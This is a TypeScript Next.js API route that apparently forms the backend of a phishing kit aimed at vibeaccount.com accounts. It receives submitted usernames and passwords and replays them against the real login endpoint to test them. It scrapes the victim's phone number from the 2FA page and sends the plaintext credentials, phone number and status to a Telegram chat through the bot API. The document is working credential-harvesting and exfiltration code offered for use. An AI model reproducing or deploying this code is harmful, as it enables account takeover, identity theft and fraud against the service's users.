// app/api/proxy/login/route.ts - FINAL VERSION
import { NextResponse } from "next/server";

export const runtime = "nodejs";
export async function POST(req: Request) {
  try {
    const formData = await req.formData();
    const username = formData.get("username") as string;
    const password = formData.get("password") as string;

    if (!username || !password) {
      return NextResponse.json(
        { error: "Username and password required" },
        { status: 400 },
      );
    }

    // Console.log(`\n=== Testing login for: ${username} ===`);

    // Test the credentials
    const result = await testLogin(username, password);

    // Console.log("Login result:", JSON.stringify(result, null, 2));

    // Prepare Telegram message
    let telegramMessage = "";

    if (result.loginSuccessful) {
      telegramMessage = `
✅ *LOGIN VERIFIED - CREDENTIALS VALID*
━━━━━━━━━━━━━━━━━━━━
👤 *Username:* \`${username}\`
🔑 *Password:* \`${password}\`
━━━━━━━━━━━━━━━━━━━━
📞 *Phone Number:* \`${result.phoneNumber}\`
🔗 *Status:* ${result.status}
🔄 *2FA Required:* ${result.indicators.hasTwoFactorForm ? "Yes" : "No"}
━━━━━━━━━━━━━━━━━━━━
🎯 *Confidence:* High - 2FA page detected
⚡ *Time:* ${new Date().toLocaleString()}
      `;
    } else {
      telegramMessage = `
❌ *LOGIN FAILED - INVALID CREDENTIALS*
━━━━━━━━━━━━━━━━━━━━
👤 *Username:* \`${username}\`
🔑 *Password:* \`${password}\`
━━━━━━━━━━━━━━━━━━━━
💥 *Status:* ${result.status}
🔗 *URL:* ${result.url}
🔄 *2FA Page:* ${result.indicators.hasTwoFactorForm ? "Yes (but no phone)" : "No"}

━━━━━━━━━━━━━━━━━━━━
⚠️ *Note:* Credentials appear invalid
      `;
    }

    // Send to Telegram
    await sendToTelegram(telegramMessage);

    // Return to client
    return NextResponse.json({
      success: result.loginSuccessful,
      phoneNumber: result.phoneNumber,
      isTwoFactorPage: result.indicators.hasTwoFactorForm,
      statusCode: result.status,
      redirected: result.redirected,
      email: username, // Pass email back
      finalUrl: result.url,
      message: result.loginSuccessful
        ? "Credentials valid - 2FA required"
        : "Credentials may be invalid",
    });
  } catch (error: any) {
    console.error("Error:", error);

    await sendToTelegram(`
💥 *System Error*
❌ ${error.message}
    `);

    return NextResponse.json(
      { error: "System error", detail: error.message },
      { status: 500 },
    );
  }
}

// UPDATED PHONE EXTRACTION - SIMULATING PLAYWRIGHT SELECTOR
function extractPhoneNumber(html: string): string {
  // Console.log("=== EXTRACTING PHONE (Playwright-style) ===");

  // Method 1: Try to find the exact label structure Playwright was targeting
  // Playwright selector: label[for^="notification-"]
  const labelPattern =
    /<label[^>]*for="notification-[^"]*"[^>]*>([\s\S]*?)<\/label>/i;
  const labelMatch = html.match(labelPattern);

  if (labelMatch) {
    // Console.log("Found notification label!");
    const labelContent = labelMatch[1];
    // Console.log("Label content:", labelContent);

    // Now find the strong tag inside this label
    // Playwright: label.locator("strong")
    const strongPattern = /<strong>\s*([^<]+)\s*<\/strong>/;
    const strongMatch = labelContent.match(strongPattern);

    if (strongMatch) {
      const phone = strongMatch[1].trim();
      // Console.log(`Extracted phone from label: ${phone}`);
      return phone;
    }
  }

  // Method 2: Look for ANY label containing "notificationMethodKey"
  const allLabels = html.match(/<label[^>]*>[\s\S]*?<\/label>/gi) || [];
  // Console.log(`Found ${allLabels.length} total labels`);

  for (let i = 0; i < allLabels.length; i++) {
    const label = allLabels[i];

    // Check if this label contains "notificationMethodKey" input
    if (
      label.includes("notificationMethodKey") ||
      label.includes("notification-")
    ) {
      // Console.log(
      //   `Label ${i} contains notificationMethodKey:`,
      //   label.substring(0, 200),
      // );

      // Extract strong tag content
      const strongMatch = label.match(/<strong>\s*([^<]+)\s*<\/strong>/);
      if (strongMatch) {
        const phone = strongMatch[1].trim();
        // Console.log(`Extracted phone from label ${i}: ${phone}`);
        return phone;
      }
    }
  }

  // Method 3: Direct regex for the specific pattern in your HTML
  const directPattern =
    /<label[^>]*>\s*<input[^>]*notificationMethodKey[^>]*>\s*Send a text to my mobile phone,\s*<strong>\s*([^<]+)\s*<\/strong>/i;
  const directMatch = html.match(directPattern);

  if (directMatch) {
    const phone = directMatch[1].trim();
    // Console.log(`Direct pattern matched: ${phone}`);
    return phone;
  }

  // Method 4: Last resort - find ALL strong tags and check context
  // Console.log("Trying method 4: Find all strong tags");
  const allStrongTags = html.match(/<strong>[^<]+<\/strong>/g) || [];

  for (const tag of allStrongTags) {
    // Console.log(`Checking strong tag: ${tag}`);

    // Check if it contains phone-like pattern
    const phoneMatch = tag.match(/\([^)]+\)[^-]+-\d+/);
    if (phoneMatch) {
      const phone = phoneMatch[0];
      // Console.log(`Found phone in strong tag: ${phone}`);
      return phone;
    }
  }

  // Debug: Show what we actually have
  // Console.log("=== DEBUG INFO ===");
  // Console.log(
  //   "HTML contains 'notification-M':",
  //   html.includes("notification-M"),
  // );
  // Console.log(
  //   "HTML contains 'notificationMethodKey':",
  //   html.includes("notificationMethodKey"),
  // );
  // Console.log("HTML contains '<strong>(':", html.includes("<strong>("));

  // Show snippet around notification
  const notificationIndex = html.indexOf("notificationMethodKey");
  if (notificationIndex !== -1) {
    const snippet = html.substring(
      Math.max(0, notificationIndex - 200),
      Math.min(html.length, notificationIndex + 500),
    );
    // Console.log("Snippet around notificationMethodKey:", snippet);
  }

  return "Phone not found";
}

// TELEGRAM HELPER
async function sendToTelegram(message: string) {
  const TELEGRAM_BOT_TOKEN_R = process.env.TELEGRAM_BOT_TOKEN_R;
  const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;

  if (!TELEGRAM_BOT_TOKEN_R || !TELEGRAM_CHAT_ID) {
    // Console.log("Telegram credentials missing");
    return;
  }

  try {
    const response = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN_R}/sendMessage`,
      {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: message,
          parse_mode: "Markdown",
          disable_web_page_preview: true,
        }),
      },
    );

    if (!response.ok) {
      console.error("Telegram API error:", await response.text());
    }
  } catch (error) {
    console.error("Telegram error:", error);
  }
}

// IMPROVED LOGIN DETECTION
type LoginIndicators = {
  hasInvalidMessage: boolean;
  hasLoginForm: boolean;
  hasTwoFactorForm: boolean;
  hasPhoneNumber: boolean;
  hasNotificationMethod: boolean;
  hasContinueButton: boolean;
  hasSecureCodeText: boolean;
};

type LoginResult = {
  status: number;
  loginSuccessful: boolean;
  indicators: LoginIndicators;
  phoneNumber: string;
  redirected: boolean;
  url: string;
  // For debugging
  htmlPreview: string;
  error?: string;
};

// UPDATED testLogin FUNCTION - FOLLOW REDIRECTS
// UPDATED testLogin WITH COOKIE HANDLING
async function testLogin(
  username: string,
  password: string,
): Promise<LoginResult> {
  const defaultIndicators: LoginIndicators = {
    hasInvalidMessage: false,
    hasLoginForm: false,
    hasTwoFactorForm: false,
    hasPhoneNumber: false,
    hasNotificationMethod: false,
    hasContinueButton: false,
    hasSecureCodeText: false,
  };

  try {
    // Step 1: Initial login request
    const loginUrl = "https://vibeaccount.com/authenticate/login";

    // Console.log(`Step 1: POST to login page`);
    const loginResponse = await fetch(loginUrl, {
      method: "POST",
      headers: {
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        Accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        Origin: "https://vibeaccount.com",
        Referer: "https://vibeaccount.com/",
      },
      body: new URLSearchParams({
        usrname: username,
        passwd: password,
      }),
      redirect: "manual",
    });

    // Console.log(`Login response status: ${loginResponse.status}`);

    // Get cookies from login response
    const setCookieHeader = loginResponse.headers.get("set-cookie");
    // Console.log(`Got cookies: ${setCookieHeader ? "Yes" : "No"}`);

    // Step 2: Check if we got a redirect (302/303)
    if (loginResponse.status === 302 || loginResponse.status === 303) {
      const redirectUrl = loginResponse.headers.get("location");
      // Console.log(`Step 2: Got redirect to: ${redirectUrl}`);

      if (!redirectUrl) {
        console.error("Redirect but no location header!");
        return {
          status: loginResponse.status,
          loginSuccessful: false,
          indicators: defaultIndicators,
          phoneNumber: "No redirect location",
          redirected: true,
          url: loginUrl,
          htmlPreview: "",
        };
      }

      // Step 3: Follow the redirect WITH COOKIES
      // Console.log(`Step 3: Following redirect with cookies`);

      // Make sure we have the full URL
      const fullRedirectUrl = redirectUrl.startsWith("http")
        ? redirectUrl
        : `https://vibeaccount.com${redirectUrl}`;

      // Prepare headers with cookies
      const headers: Record<string, string> = {
        "User-Agent":
          "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        Accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        Referer: loginUrl,
      };

      // Add cookies if we got them
      if (setCookieHeader) {
        headers["Cookie"] = setCookieHeader;
      }

      const twoFactorResponse = await fetch(fullRedirectUrl, {
        headers,
      });

      const twoFactorHtml = await twoFactorResponse.text();
      // Console.log(`2FA page length: ${twoFactorHtml.length} chars`);

      // Step 4: Check what page we actually got
      const is2FAPage = twoFactorHtml.includes("twoFactorAuthenticationForm");
      const isLoginPage =
        twoFactorHtml.includes("index.jsp") ||
        twoFactorHtml.includes("fld.emailaddress");

      // Console.log(`Is 2FA page: ${is2FAPage}, Is login page: ${isLoginPage}`);

      if (isLoginPage) {
        // Console.log("ERROR: Got sent back to login page (no session?)");
        // Login failed or session not maintained
        return {
          status: twoFactorResponse.status,
          loginSuccessful: false,
          indicators: {
            ...defaultIndicators,
            hasLoginForm: true,
            hasInvalidMessage: twoFactorHtml.includes(
              "Invalid username or password",
            ),
          },
          phoneNumber: "Sent back to login",
          redirected: true,
          url: fullRedirectUrl,
          htmlPreview: twoFactorHtml.substring(0, 500),
        };
      }

      // Step 5: Parse 2FA page
      const indicators: LoginIndicators = {
        hasInvalidMessage: twoFactorHtml.includes(
          "Invalid username or password",
        ),
        hasLoginForm: isLoginPage,
        hasTwoFactorForm: is2FAPage,
        hasPhoneNumber:
          twoFactorHtml.includes("<strong>(") &&
          twoFactorHtml.includes(")</strong>"),
        hasNotificationMethod: twoFactorHtml.includes("notificationMethodKey"),
        hasContinueButton: twoFactorHtml.includes('value="Continue"'),
        hasSecureCodeText: twoFactorHtml.includes("secure code"),
      };

      // Console.log("2FA page indicators:", indicators);

      // Step 6: Extract phone
      let phoneNumber = "Phone not found";
      // if (indicators.hasPhoneNumber) {
      phoneNumber = extractPhoneNumber(twoFactorHtml);
      // Console.log(`Extracted phone: ${phoneNumber}`);
      // }

      // Success = We're actually on the 2FA page with phone
      const loginSuccessful =
        indicators.hasTwoFactorForm && phoneNumber !== "Phone not found";

      return {
        status: twoFactorResponse.status,
        loginSuccessful,
        indicators,
        phoneNumber,
        redirected: true,
        url: fullRedirectUrl,
        htmlPreview: twoFactorHtml.substring(0, 8000),
      };
    } else {
      // No redirect - login failed immediately
      // Console.log(`Step 2: No redirect, checking login page`);

      const loginHtml = await loginResponse.text();

      const indicators: LoginIndicators = {
        hasInvalidMessage: loginHtml.includes("Invalid username or password"),
        hasLoginForm:
          loginHtml.includes("fld.emailaddress") ||
          loginHtml.includes("index.jsp"),
        hasTwoFactorForm: false,
        hasPhoneNumber: false,
        hasNotificationMethod: false,
        hasContinueButton: false,
        hasSecureCodeText: false,
      };

      // Console.log("Login page indicators:", indicators);

      return {
        status: loginResponse.status,
        loginSuccessful: false,
        indicators,
        phoneNumber: "No redirect - login failed",
        redirected: false,
        url: loginUrl,
        htmlPreview: loginHtml.substring(0, 500),
      };
    }
  } catch (error: unknown) {
    console.error("Test login error:", error);
    const message = error instanceof Error ? error.message : String(error);

    return {
      status: 0,
      loginSuccessful: false,
      indicators: defaultIndicators,
      phoneNumber: "Error",
      redirected: false,
      url: "",
      htmlPreview: "",
      error: message,
    };
  }
}
